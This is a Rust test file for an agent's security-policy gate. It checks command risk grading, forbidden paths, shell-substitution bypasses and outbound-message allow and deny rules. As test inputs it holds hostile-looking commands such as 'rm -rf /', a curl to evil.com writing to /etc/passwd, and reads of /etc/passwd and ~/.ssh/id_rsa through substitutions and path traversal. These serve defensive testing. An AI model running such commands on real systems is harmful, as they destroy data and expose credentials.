use super::*;

#[test]
fn gate_decision_unaffected_when_audit_write_fails() {
    // Point the workspace at a file (not a dir) so audit.log can never be
    // created; the gate decision must still hold both ways.
    let tmp = tempfile::TempDir::new().expect("test: temp");
    let bogus = tmp.path().join("not_a_dir");
    std::fs::write(&bogus, b"x").expect("test: write file");

    let deny_policy = SecurityPolicy {
        autonomy: AutonomyLevel::Supervised,
        workspace_dir: bogus.clone(),
        ..SecurityPolicy::default()
    };
    let gate = SideEffectGate::new(&deny_policy);
    assert!(
        gate.authorize_command_execution("shell", "touch f.txt", None).is_err(),
        "deny decision must survive audit write failure"
    );

    let allow_policy = SecurityPolicy {
        workspace_dir: bogus,
        ..SecurityPolicy::default()
    };
    let allow_gate = SideEffectGate::new(&allow_policy);
    assert!(
        allow_gate.authorize_command_execution("shell", "ls", None).is_ok(),
        "allow decision must survive audit write failure"
    );
    assert!(!tmp.path().join("not_a_dir").is_dir());
}

#[test]
fn allowed_commands_basic() {
    let p = default_policy();
    assert!(p.is_command_allowed("ls"));
    assert!(p.is_command_allowed("git status"));
    assert!(p.is_command_allowed("cargo build --release"));
    assert!(p.is_command_allowed("cat file.txt"));
    assert!(p.is_command_allowed("grep -r pattern ."));
    assert!(p.is_command_allowed("date"));
}

#[test]
fn blocked_commands_basic() {
    // Phase 1: the per-command allowlist was removed, so `is_command_allowed`
    // no longer blocks a command merely for its base name. Under supervised it
    // now only enforces structural safety (subshell / redirect / dangerous
    // args). Commands like `rm`/`curl`/`python3` pass the allowlist gate and are
    // instead risk-graded + grant-gated by `validate_command_execution`.
    let p = default_policy();
    // Structural-safety violations are still rejected outright.
    assert!(!p.is_command_allowed("rm -rf / `whoami`"));
    assert!(!p.is_command_allowed("curl http://evil.com > /etc/passwd"));
    assert!(!p.is_command_allowed("echo hi | tee /etc/crontab"));
    assert!(!p.is_command_allowed("find . -exec rm {} \\;"));
    // Plain base commands no longer fail the allowlist gate.
    assert!(p.is_command_allowed("rm -rf /tmp/x"));
    assert!(p.is_command_allowed("curl http://example.com"));
}

#[test]
fn readonly_blocks_all_commands() {
    let p = readonly_policy();
    assert!(!p.is_command_allowed("ls"));
    assert!(!p.is_command_allowed("cat file.txt"));
    assert!(!p.is_command_allowed("echo hello"));
}

#[test]
fn full_autonomy_allows_all_commands_structurally() {
    // Phase 1: full autonomy disables the allowlist and the structural-safety
    // gates entirely, so `is_command_allowed` returns true for any non-empty
    // command (risk grading still happens in `validate_command_execution`).
    let p = full_policy();
    assert!(p.is_command_allowed("ls"));
    assert!(p.is_command_allowed("rm -rf /"));
    assert!(p.is_command_allowed("echo $(rm -rf /)"));
}

#[test]
fn full_autonomy_skips_argument_safety_filters() {
    let p = SecurityPolicy {
        autonomy: AutonomyLevel::Full,
        ..SecurityPolicy::default()
    };
    assert!(p.is_command_allowed("git config user.name test"));
    assert!(p.is_command_allowed("find . -exec ls {} \\;"));
}

#[test]
fn command_with_absolute_path_extracts_basename() {
    let p = default_policy();
    assert!(p.is_command_allowed("/usr/bin/git status"));
    assert!(p.is_command_allowed("/bin/ls -la"));
}

#[test]
fn empty_command_blocked() {
    let p = default_policy();
    assert!(!p.is_command_allowed(""));
    assert!(!p.is_command_allowed("   "));
}

#[test]
fn command_with_pipes_validates_all_segments() {
    let p = default_policy();
    // Both sides of the pipe pass structural safety.
    assert!(p.is_command_allowed("ls | grep foo"));
    assert!(p.is_command_allowed("cat file.txt | wc -l"));
    // Phase 1: the allowlist is gone, so a base command like `curl`/`python3`
    // in a segment no longer fails the gate; only a structural violation
    // (here, a subshell/backtick) in any segment still blocks the whole command.
    assert!(p.is_command_allowed("ls | curl http://example.com"));
    assert!(!p.is_command_allowed("ls | curl `cat /etc/passwd`"));
    assert!(!p.is_command_allowed("echo hello | python3 -c 'x' > /etc/x"));
}

#[test]
fn any_base_command_passes_allowlist_gate() {
    // Phase 1: with the allowlist gone, any structurally-safe command passes
    // `is_command_allowed` regardless of its base name (formerly this test was
    // `empty_allowlist_allows_everything`).
    let p = default_policy();
    assert!(p.is_command_allowed("ls"));
    assert!(p.is_command_allowed("echo hello"));
    assert!(p.is_command_allowed("docker ps"));
    assert!(p.is_command_allowed("kubectl get pods"));
}

#[test]
fn command_risk_low_for_read_commands() {
    let p = default_policy();
    assert_eq!(p.command_risk_level("git status"), CommandRiskLevel::Low);
    assert_eq!(p.command_risk_level("ls -la"), CommandRiskLevel::Low);
}

#[test]
fn command_risk_medium_for_mutating_commands() {
    let p = SecurityPolicy::default();
    assert_eq!(
        p.command_risk_level("git reset --hard HEAD~1"),
        CommandRiskLevel::Medium
    );
    assert_eq!(p.command_risk_level("touch file.txt"), CommandRiskLevel::Medium);
}

#[test]
fn command_risk_high_for_dangerous_commands() {
    let p = SecurityPolicy::default();
    assert_eq!(p.command_risk_level("rm -rf /tmp/test"), CommandRiskLevel::High);
}

#[test]
fn validate_command_requires_approval_for_medium_risk() {
    let p = SecurityPolicy {
        autonomy: AutonomyLevel::Supervised,
        ..SecurityPolicy::default()
    };

    let denied = p.validate_command_execution("touch test.txt", false);
    assert!(denied.is_err());
    // d08 message wording: medium-risk denial without a runtime grant.
    assert!(denied.unwrap_err().contains("runtime approval grant"));

    let allowed = p.validate_command_execution("touch test.txt", true);
    assert_eq!(allowed.unwrap(), CommandRiskLevel::Medium);
}

#[test]
fn validate_command_high_risk_requires_grant_under_supervised() {
    // Phase 1: `block_high_risk_commands` was removed. Under supervised a
    // high-risk command is gated like any medium/high op — denied without a
    // runtime grant, allowed (graded High) with one.
    let p = SecurityPolicy {
        autonomy: AutonomyLevel::Supervised,
        ..SecurityPolicy::default()
    };

    let denied = p.validate_command_execution("rm -rf tmp/test", false);
    assert!(denied.is_err());
    assert!(denied.unwrap_err().contains("runtime approval grant"));

    let allowed = p.validate_command_execution("rm -rf tmp/test", true);
    assert_eq!(allowed.unwrap(), CommandRiskLevel::High);
}

#[test]
fn validate_command_rejects_forbidden_path_for_supervised_and_full() {
    for autonomy in [AutonomyLevel::Supervised, AutonomyLevel::Full] {
        let policy = SecurityPolicy {
            autonomy,
            ..SecurityPolicy::default()
        };
        for command in ["cat /etc/passwd", "cat </etc/passwd", "cat</etc/passwd"] {
            let error = policy
                .validate_command_execution(command, true)
                .expect_err("forbidden path must be rejected");
            assert_eq!(error, "forbidden path argument: /etc/passwd");
        }
        assert!(
            policy
                .validate_command_execution("echo 'literal </etc/passwd in documentation'", true)
                .is_ok(),
            "quoted redirection-like prose must remain literal"
        );
    }
}

#[test]
fn validate_command_rejects_dynamic_shell_paths_but_preserves_single_quote_literals() {
    for autonomy in [AutonomyLevel::Supervised, AutonomyLevel::Full] {
        let policy = SecurityPolicy {
            autonomy,
            ..SecurityPolicy::default()
        };
        for (command, expected_error) in [
            (
                r#"cat "$HOME/.ssh/id_rsa""#,
                "forbidden dynamic path argument: $HOME/.ssh/id_rsa",
            ),
            ("X=/etc/passwd; cat <$X", "forbidden dynamic path argument: $X"),
            ("cat $FILE", "forbidden dynamic path argument: $FILE"),
            (
                "FILE=/etc/passwd; command cat $FILE",
                "forbidden dynamic path argument: $FILE",
            ),
            (
                "FILE=/etc/passwd; eval 'cat $FILE'",
                "forbidden dynamic path argument: $FILE",
            ),
            (
                r#"FILE=/etc/passwd sh -c 'cat "$FILE"'"#,
                "forbidden dynamic path argument: $FILE",
            ),
            (
                r#"python -c 'open("/etc/passwd").read()'"#,
                "forbidden path argument: /etc/passwd",
            ),
        ] {
            let error = policy
                .validate_command_execution(command, true)
                .expect_err("dynamic shell path must fail closed");
            assert_eq!(error, expected_error);
        }
        assert!(
            policy.validate_command_execution("echo '$HOME/.ssh'", true).is_ok(),
            "single-quoted dollar expressions are literal"
        );
        for command in ["echo $HOME", "printf $KEY", "sleep $SECONDS"] {
            assert!(
                policy.validate_command_execution(command, true).is_ok(),
                "benign no-slash dynamic argument should remain compatible: {command}"
            );
        }
        for command in ["sh ./script.sh", "python script.py", "python ./script.py"] {
            assert!(
                policy.validate_command_execution(command, true).is_ok(),
                "literal relative interpreter script should remain compatible: {command}"
            );
        }
    }
}

#[test]
fn validate_command_rejects_active_substitutions_but_allows_single_quoted_prose() {
    for autonomy in [AutonomyLevel::Supervised, AutonomyLevel::Full] {
        let policy = SecurityPolicy {
            autonomy,
            ..SecurityPolicy::default()
        };
        for command in [
            r#"cat `printf '\057etc\057passwd'`"#,
            r#"echo "$(cat /etc/passwd)""#,
            "cat <(printf secret)",
            "cat >(cat)",
        ] {
            assert_eq!(
                policy
                    .validate_command_execution(command, true)
                    .expect_err("active substitution must fail closed"),
                "forbidden active shell substitution"
            );
        }
        for command in [
            "echo '$(cat /etc/passwd)'",
            "echo 'literal `cat /etc/passwd` prose'",
            "echo 'literal <(cat /etc/passwd) prose'",
        ] {
            assert!(
                policy.validate_command_execution(command, true).is_ok(),
                "single-quoted substitution-like prose must remain literal: {command}"
            );
        }
    }
}

#[test]
fn validate_command_folds_line_continuations_before_substitution_policy_parsing() {
    let continued = [
        "echo $\\\n(printf secret)",
        "cat <\\\n(printf secret)",
        "echo $\\\r\n(printf secret)",
        "cat <\\\r\n(printf secret)",
    ];
    let direct = ["echo $(printf secret)", "cat <(printf secret)"];
    let single_quoted = [
        "echo 'literal $\\\n(printf secret) prose'",
        "echo 'literal <\\\r\n(printf secret) prose'",
    ];

    for autonomy in [AutonomyLevel::Supervised, AutonomyLevel::Full] {
        let policy = SecurityPolicy {
            autonomy,
            ..SecurityPolicy::default()
        };
        for command in continued.into_iter().chain(direct) {
            assert_eq!(
                policy
                    .validate_command_execution(command, true)
                    .expect_err("continued and direct substitutions must fail closed"),
                "forbidden active shell substitution"
            );
        }
        for command in single_quoted {
            assert!(
                policy.validate_command_execution(command, true).is_ok(),
                "single-quoted backslash-newline prose must remain literal: {command:?}"
            );
        }
    }
}

#[test]
fn fold_shell_line_continuations_honors_quotes_crlf_and_backslash_parity() {
    assert_eq!(fold_shell_line_continuations("echo $\\\n(value)"), "echo $(value)");
    assert_eq!(fold_shell_line_continuations("echo $\\\r\n(value)"), "echo $(value)");
    assert_eq!(
        fold_shell_line_continuations("echo \"$\\\n(value)\""),
        "echo \"$(value)\""
    );

    let single_quoted = "echo 'literal \\\nprose'";
    assert_eq!(fold_shell_line_continuations(single_quoted), single_quoted);

    let even_backslashes = ["echo ", r"\\", "\nnext"].concat();
    assert_eq!(fold_shell_line_continuations(&even_backslashes), even_backslashes);
    let odd_backslashes = ["echo ", r"\\\", "\nnext"].concat();
    assert_eq!(
        fold_shell_line_continuations(&odd_backslashes),
        ["echo ", r"\\", "next"].concat()
    );
}

#[test]
fn structural_path_and_risk_parsers_use_the_folded_command() {
    let supervised = default_policy();
    assert!(!supervised.is_command_allowed("find . -e\\\nxec printf {} \\;"));
    assert!(!supervised.is_command_allowed("find . -exec printf {} \\;"));

    for autonomy in [AutonomyLevel::Supervised, AutonomyLevel::Full] {
        let policy = SecurityPolicy {
            autonomy,
            ..SecurityPolicy::default()
        };
        for command in ["cat /etc/pass\\\nwd", "cat /etc/passwd"] {
            assert_eq!(
                policy
                    .validate_command_execution(command, true)
                    .expect_err("continued and direct forbidden paths must both fail closed"),
                "forbidden path argument: /etc/passwd"
            );
        }
        assert_eq!(policy.command_risk_level("r\\\nm -rf tmp"), CommandRiskLevel::High);
        assert_eq!(policy.command_risk_level("rm -rf tmp"), CommandRiskLevel::High);
    }
}

#[test]
fn validate_command_full_mode_skips_medium_risk_approval_gate() {
    let p = SecurityPolicy {
        autonomy: AutonomyLevel::Full,
        ..SecurityPolicy::default()
    };

    let result = p.validate_command_execution("touch test.txt", false);
    assert_eq!(result.unwrap(), CommandRiskLevel::Medium);
}

#[test]
fn validate_command_rejects_background_chain_bypass() {
    let p = default_policy();
    let result = p.validate_command_execution("ls & python3 -c 'print(1)'", false);
    assert!(result.is_err());
    assert!(result.unwrap_err().contains("not allowed"));
}

#[test]
fn relative_paths_allowed() {
    let p = default_policy();
    assert!(p.is_path_allowed("file.txt"));
    assert!(p.is_path_allowed("src/main.rs"));
    assert!(p.is_path_allowed("deep/nested/dir/file.txt"));
}

#[test]
fn path_traversal_blocked() {
    let p = default_policy();
    assert!(!p.is_path_allowed("../etc/passwd"));
    assert!(!p.is_path_allowed("../../root/.ssh/id_rsa"));
    assert!(!p.is_path_allowed("foo/../../../etc/shadow"));
    assert!(!p.is_path_allowed(".."));
}

#[test]
fn absolute_paths_outside_workspace_blocked_when_workspace_only() {
    let p = default_policy();
    assert!(!p.is_path_allowed("/etc/passwd"));
    assert!(!p.is_path_allowed("/root/.ssh/id_rsa"));
    assert!(!p.is_path_allowed("/tmp/file.txt"));
}

#[test]
fn absolute_paths_allowed_when_not_workspace_only() {
    let p = SecurityPolicy {
        workspace_only: false,
        forbidden_paths: vec![],
        ..SecurityPolicy::default()
    };
    assert!(p.is_path_allowed("/tmp/file.txt"));
}

#[test]
fn forbidden_paths_blocked() {
    let p = SecurityPolicy {
        workspace_only: false,
        ..SecurityPolicy::default()
    };
    assert!(!p.is_path_allowed("/etc/passwd"));
    assert!(!p.is_path_allowed("/root/.bashrc"));
    assert!(!p.is_path_allowed("~/.ssh/id_rsa"));
    assert!(!p.is_path_allowed("~/.gnupg/pubring.kbx"));
}

#[test]
fn empty_path_allowed() {
    let p = default_policy();
    assert!(p.is_path_allowed(""));
}

#[test]
fn dotfile_in_workspace_allowed() {
    let p = default_policy();
    assert!(p.is_path_allowed(".gitignore"));
    assert!(p.is_path_allowed(".env"));
}

#[test]
fn outbound_same_channel_allowed_without_any_rule() {
    let p = make_scope_policy(vec![], true);
    assert!(p.is_outbound_allowed(
        AutonomyLevel::Supervised,
        "alice",
        "wacli",
        "direct",
        "wacli",
        "+15550001111"
    ));
}

#[test]
fn outbound_same_channel_allowed_even_when_scope_default_is_deny() {
    // `autonomy.scopes.default` governs tool access, not recipients.
    let p = make_scope_policy(vec![], false);
    assert!(p.is_outbound_allowed(
        AutonomyLevel::Supervised,
        "alice",
        "wacli",
        "direct",
        "wacli",
        "+15550001111"
    ));
}

#[test]
fn outbound_cross_channel_denied_without_send_allow() {
    let p = make_scope_policy(vec![], true);
    assert!(!p.is_outbound_allowed(
        AutonomyLevel::Supervised,
        "alice",
        "wacli",
        "direct",
        "telegram",
        "12345"
    ));
}

#[test]
fn outbound_cross_channel_allowed_by_send_allow() {
    let p = make_scope_policy(vec![outbound_rule(Some("wacli"), &["telegram:*"], &[])], true);
    assert!(p.is_outbound_allowed(
        AutonomyLevel::Supervised,
        "alice",
        "wacli",
        "direct",
        "telegram",
        "12345"
    ));
    // A destination outside the whitelist stays denied, same channel included.
    assert!(!p.is_outbound_allowed(AutonomyLevel::Supervised, "alice", "wacli", "direct", "discord", "99"));
    assert!(!p.is_outbound_allowed(AutonomyLevel::Supervised, "alice", "wacli", "direct", "wacli", "+1"));
}

#[test]
fn outbound_send_deny_blocks_same_channel() {
    let p = make_scope_policy(vec![outbound_rule(None, &[], &["*:+15550001111"])], true);
    assert!(!p.is_outbound_allowed(
        AutonomyLevel::Supervised,
        "alice",
        "wacli",
        "direct",
        "wacli",
        "+15550001111"
    ));
    assert!(p.is_outbound_allowed(
        AutonomyLevel::Supervised,
        "alice",
        "wacli",
        "direct",
        "wacli",
        "+15550002222"
    ));
}

#[test]
fn outbound_send_deny_outranks_send_allow() {
    let p = make_scope_policy(vec![outbound_rule(None, &["*"], &["telegram:12345"])], true);
    assert!(!p.is_outbound_allowed(
        AutonomyLevel::Supervised,
        "alice",
        "wacli",
        "direct",
        "telegram",
        "12345"
    ));
    // Same rule still allows every other destination via the wildcard allow.
    assert!(p.is_outbound_allowed(
        AutonomyLevel::Supervised,
        "alice",
        "wacli",
        "direct",
        "telegram",
        "67890"
    ));
}

/// R2: a rule carrying no outbound entry is not an outbound rule and must
/// not consume the decision. Before the fix the first matching rule won
/// outright, so an unrelated rule matching the same scope disabled every
/// later `send_deny` silently — the operator saw no error and no denial.
#[test]
fn outbound_rule_without_send_entries_does_not_shadow_a_later_send_deny() {
    let mut tools_only = outbound_rule(Some("wacli"), &[], &[]);
    tools_only.tools_deny = vec!["shell".to_string()];
    let p = make_scope_policy(vec![tools_only, outbound_rule(None, &[], &["*"])], true);
    // The `tools_deny`-only rule matches first but says nothing about
    // recipients, so the deny-everything rule below it still applies.
    assert!(!p.is_outbound_allowed(AutonomyLevel::Supervised, "alice", "wacli", "direct", "wacli", "+1"));
    // Its tool semantics are untouched: first-match-wins still governs those.
    assert!(!p.is_tool_allowed("shell", "alice", "wacli", "direct"));
}

/// R2: `send_deny` sweeps every matching rule, so an earlier rule that does
/// carry outbound entries cannot shadow a later denial either.
#[test]
fn outbound_send_deny_is_reachable_behind_an_earlier_outbound_rule() {
    let p = make_scope_policy(
        vec![
            outbound_rule(Some("wacli"), &["wacli:*"], &[]),
            outbound_rule(None, &[], &["wacli:+15550001111"]),
        ],
        true,
    );
    assert!(!p.is_outbound_allowed(
        AutonomyLevel::Supervised,
        "alice",
        "wacli",
        "direct",
        "wacli",
        "+15550001111"
    ));
    // Everything else still rides the first rule's whitelist.
    assert!(p.is_outbound_allowed(
        AutonomyLevel::Supervised,
        "alice",
        "wacli",
        "direct",
        "wacli",
        "+15550002222"
    ));
}

/// R2 zero-regression: rule ordering still decides which whitelist applies,
/// and a rule whose criteria do not match is still skipped entirely.
#[test]
fn outbound_first_matching_whitelist_still_decides() {
    let p = make_scope_policy(
        vec![
            outbound_rule(Some("wacli"), &["telegram:*"], &[]),
            outbound_rule(None, &["*"], &[]),
        ],
        true,
    );
    assert!(p.is_outbound_allowed(
        AutonomyLevel::Supervised,
        "alice",
        "wacli",
        "direct",
        "telegram",
        "12345"
    ));
    assert!(!p.is_outbound_allowed(AutonomyLevel::Supervised, "alice", "wacli", "direct", "discord", "99"));
    // A telegram turn skips the first rule and lands on the wildcard one.
    assert!(p.is_outbound_allowed(
        AutonomyLevel::Supervised,
        "alice",
        "telegram",
        "direct",
        "discord",
        "99"
    ));
}

/// R2 zero-regression: with no `send_*` entry configured anywhere, every
/// rule is skipped and the same-channel default is exactly today's answer.
#[test]
fn outbound_rules_without_send_entries_leave_the_default_untouched() {
    let mut tools_only = outbound_rule(None, &[], &[]);
    tools_only.tools_deny = vec!["*".to_string()];
    let p = make_scope_policy(vec![tools_only], true);
    assert!(p.is_outbound_allowed(AutonomyLevel::Supervised, "alice", "wacli", "direct", "wacli", "+1"));
    assert!(!p.is_outbound_allowed(AutonomyLevel::Supervised, "alice", "wacli", "direct", "telegram", "+1"));
}

#[test]
fn outbound_entry_channel_scoping_is_exact() {
    let p = make_scope_policy(vec![outbound_rule(None, &[], &["signal:+1"])], true);
    assert!(!p.is_outbound_allowed(AutonomyLevel::Supervised, "alice", "signal", "direct", "signal", "+1"));
    // Same recipient on a different channel is untouched by the entry.
    assert!(p.is_outbound_allowed(AutonomyLevel::Supervised, "alice", "wacli", "direct", "wacli", "+1"));
}

#[test]
fn outbound_entry_recipient_may_contain_colons() {
    // The entry is still split at its *first* colon, so the recipient half
    // keeps every colon it was written with.
    let p = make_scope_policy(vec![outbound_rule(None, &[], &["telegram:12345:678"])], true);
    assert!(!p.is_outbound_allowed(
        AutonomyLevel::Supervised,
        "alice",
        "telegram",
        "group",
        "telegram",
        "12345:678"
    ));
    // A colon in a non-JID recipient is part of the identifier — a Telegram
    // forum topic is not its parent chat — so it is never folded away.
    assert!(p.is_outbound_allowed(
        AutonomyLevel::Supervised,
        "alice",
        "telegram",
        "group",
        "telegram",
        "12345"
    ));
}

/// A JID's device suffix is transport detail, in either position wacli
/// emits it, and the server is a case-insensitive domain.
#[test]
fn outbound_send_deny_folds_jid_device_suffix_and_server_case() {
    let p = make_scope_policy(vec![outbound_rule(None, &[], &["wacli:1234@s.whatsapp.net"])], true);
    assert!(!p.is_outbound_allowed(
        AutonomyLevel::Supervised,
        "alice",
        "wacli",
        "direct",
        "wacli",
        "1234@s.whatsapp.net"
    ));
    assert!(!p.is_outbound_allowed(
        AutonomyLevel::Supervised,
        "alice",
        "wacli",
        "direct",
        "wacli",
        "1234:2@s.whatsapp.net"
    ));
    assert!(!p.is_outbound_allowed(
        AutonomyLevel::Supervised,
        "alice",
        "wacli",
        "direct",
        "wacli",
        "1234@s.whatsapp.net:2"
    ));
    assert!(!p.is_outbound_allowed(
        AutonomyLevel::Supervised,
        "alice",
        "wacli",
        "direct",
        "wacli",
        "1234@S.WhatsApp.Net"
    ));
    // A different account is untouched.
    assert!(p.is_outbound_allowed(
        AutonomyLevel::Supervised,
        "alice",
        "wacli",
        "direct",
        "wacli",
        "9999@s.whatsapp.net"
    ));
}

/// The WhatsApp Cloud API strips a leading `+` before sending, so the two
/// spellings are one account and a deny entry must catch both.
#[test]
fn outbound_send_deny_folds_leading_plus() {
    let p = make_scope_policy(vec![outbound_rule(None, &[], &["whatsapp:+15550001111"])], true);
    assert!(!p.is_outbound_allowed(
        AutonomyLevel::Supervised,
        "alice",
        "whatsapp",
        "direct",
        "whatsapp",
        "+15550001111"
    ));
    assert!(!p.is_outbound_allowed(
        AutonomyLevel::Supervised,
        "alice",
        "whatsapp",
        "direct",
        "whatsapp",
        "15550001111"
    ));
    assert!(p.is_outbound_allowed(
        AutonomyLevel::Supervised,
        "alice",
        "whatsapp",
        "direct",
        "whatsapp",
        "15550002222"
    ));
}

/// Signal classifies a recipient as a UUID with `Uuid::parse_str`, which
/// accepts the hyphenless and upper-case spellings too.
#[test]
fn outbound_send_deny_folds_uuid_spelling() {
    let p = make_scope_policy(
        vec![outbound_rule(
            None,
            &[],
            &["signal:2b1d0e7a-9c3f-4a5b-8d6e-7f0a1b2c3d4e"],
        )],
        true,
    );
    for spelling in [
        "2b1d0e7a-9c3f-4a5b-8d6e-7f0a1b2c3d4e",
        "2B1D0E7A-9C3F-4A5B-8D6E-7F0A1B2C3D4E",
        "2b1d0e7a9c3f4a5b8d6e7f0a1b2c3d4e",
    ] {
        assert!(
            !p.is_outbound_allowed(
                AutonomyLevel::Supervised,
                "alice",
                "signal",
                "direct",
                "signal",
                spelling
            ),
            "{spelling} should be denied"
        );
    }
    assert!(p.is_outbound_allowed(
        AutonomyLevel::Supervised,
        "alice",
        "signal",
        "direct",
        "signal",
        "+15550001111"
    ));
}

/// Folding widens denial only. A whitelist is matched exactly, because a
/// wrong guess about two spellings must never *grant* reach.
#[test]
fn outbound_send_allow_is_never_widened_by_alias_folding() {
    let p = make_scope_policy(vec![outbound_rule(None, &["wacli:1234@s.whatsapp.net"], &[])], true);
    assert!(p.is_outbound_allowed(
        AutonomyLevel::Supervised,
        "alice",
        "wacli",
        "direct",
        "wacli",
        "1234@s.whatsapp.net"
    ));
    assert!(!p.is_outbound_allowed(
        AutonomyLevel::Supervised,
        "alice",
        "wacli",
        "direct",
        "wacli",
        "1234:2@s.whatsapp.net"
    ));
}

/// The channel half of a deny entry is never folded — only the recipient is.
#[test]
fn outbound_deny_folding_does_not_cross_channels() {
    let p = make_scope_policy(vec![outbound_rule(None, &[], &["wacli:+1234"])], true);
    assert!(!p.is_outbound_allowed(AutonomyLevel::Supervised, "alice", "wacli", "direct", "wacli", "1234"));
    assert!(p.is_outbound_allowed(
        AutonomyLevel::Supervised,
        "alice",
        "telegram",
        "direct",
        "telegram",
        "1234"
    ));
}

/// A LID and the same contact's phone JID are different numbers, so no
/// string fold can connect them. The documented answer is to list both, or
/// to deny the channel outright.
#[test]
fn outbound_send_deny_cannot_fold_a_lid_onto_a_phone_jid() {
    let phone_only = make_scope_policy(vec![outbound_rule(None, &[], &["wacli:1234@s.whatsapp.net"])], true);
    assert!(phone_only.is_outbound_allowed(
        AutonomyLevel::Supervised,
        "alice",
        "wacli",
        "direct",
        "wacli",
        "5678@lid"
    ));

    let both = make_scope_policy(
        vec![outbound_rule(
            None,
            &[],
            &["wacli:1234@s.whatsapp.net", "wacli:5678@lid"],
        )],
        true,
    );
    assert!(!both.is_outbound_allowed(
        AutonomyLevel::Supervised,
        "alice",
        "wacli",
        "direct",
        "wacli",
        "1234@s.whatsapp.net"
    ));
    assert!(!both.is_outbound_allowed(
        AutonomyLevel::Supervised,
        "alice",
        "wacli",
        "direct",
        "wacli",
        "5678@lid"
    ));

    let whole_channel = make_scope_policy(vec![outbound_rule(None, &[], &["wacli:*"])], true);
    assert!(!whole_channel.is_outbound_allowed(
        AutonomyLevel::Supervised,
        "alice",
        "wacli",
        "direct",
        "wacli",
        "5678@lid"
    ));
}

#[test]
fn fold_recipient_leaves_an_already_canonical_identifier_alone() {
    assert_eq!(fold_recipient("1234@s.whatsapp.net"), "1234@s.whatsapp.net");
    assert_eq!(fold_recipient("12345"), "12345");
    assert_eq!(fold_recipient("12345:678"), "12345:678");
    assert_eq!(fold_recipient(" +15550001111 "), "15550001111");
}

/// The whole shape of this predicate, in one assertion: nothing configured
/// means nobody may assign. That is the opposite of the outbound default,
/// and it is the point — an assignment starts work on another entry point,
/// so silence has to mean no.
///
/// MUTATION GUARD: make the final fallthrough allow instead of deny and
/// this test fails.
#[test]
fn assignment_is_denied_when_nothing_is_configured() {
    let p = assign_policy(vec![], &[]);
    assert!(!p.is_assignment_allowed("+15550001111", "wacli", "direct", "workstation", "session-1"));
    // Not even a scope default of "allow" opens it: that governs tools.
    let permissive = SecurityPolicy {
        scope_default_allow: true,
        ..assign_policy(vec![], &[])
    };
    assert!(!permissive.is_assignment_allowed("+15550001111", "wacli", "direct", "workstation", "session-1"));
}

/// The owner path: a `{channel}:{sender}` entry naming this correspondent.
///
/// MUTATION GUARD: drop the `assign_owners` check and this test fails.
#[test]
fn an_owner_may_assign_to_any_session() {
    let p = assign_policy(vec![], &["wacli:+15550001111"]);
    assert!(p.is_assignment_allowed("+15550001111", "wacli", "direct", "workstation", "session-1"));
    assert!(p.is_assignment_allowed("+15550001111", "wacli", "group", "laptop", "session-2"));
    // A different sender, and the same sender on a different channel, are
    // not that owner.
    assert!(!p.is_assignment_allowed("+15550009999", "wacli", "direct", "workstation", "session-1"));
    assert!(!p.is_assignment_allowed("+15550001111", "telegram", "direct", "workstation", "session-1"));
}

/// The scope-rule path: an explicit grant to one labelled session.
#[test]
fn an_assign_allow_rule_grants_reach_to_the_sessions_it_names() {
    let p = assign_policy(vec![assign_rule(Some("wacli"), &["workstation:*"], &[])], &[]);
    assert!(p.is_assignment_allowed("+15550001111", "wacli", "direct", "workstation", "session-1"));
    // A session the whitelist does not name stays denied.
    assert!(!p.is_assignment_allowed("+15550001111", "wacli", "direct", "laptop", "session-2"));
    // And the rule's own criteria still have to match.
    assert!(!p.is_assignment_allowed("+15550001111", "telegram", "direct", "workstation", "session-1"));
}
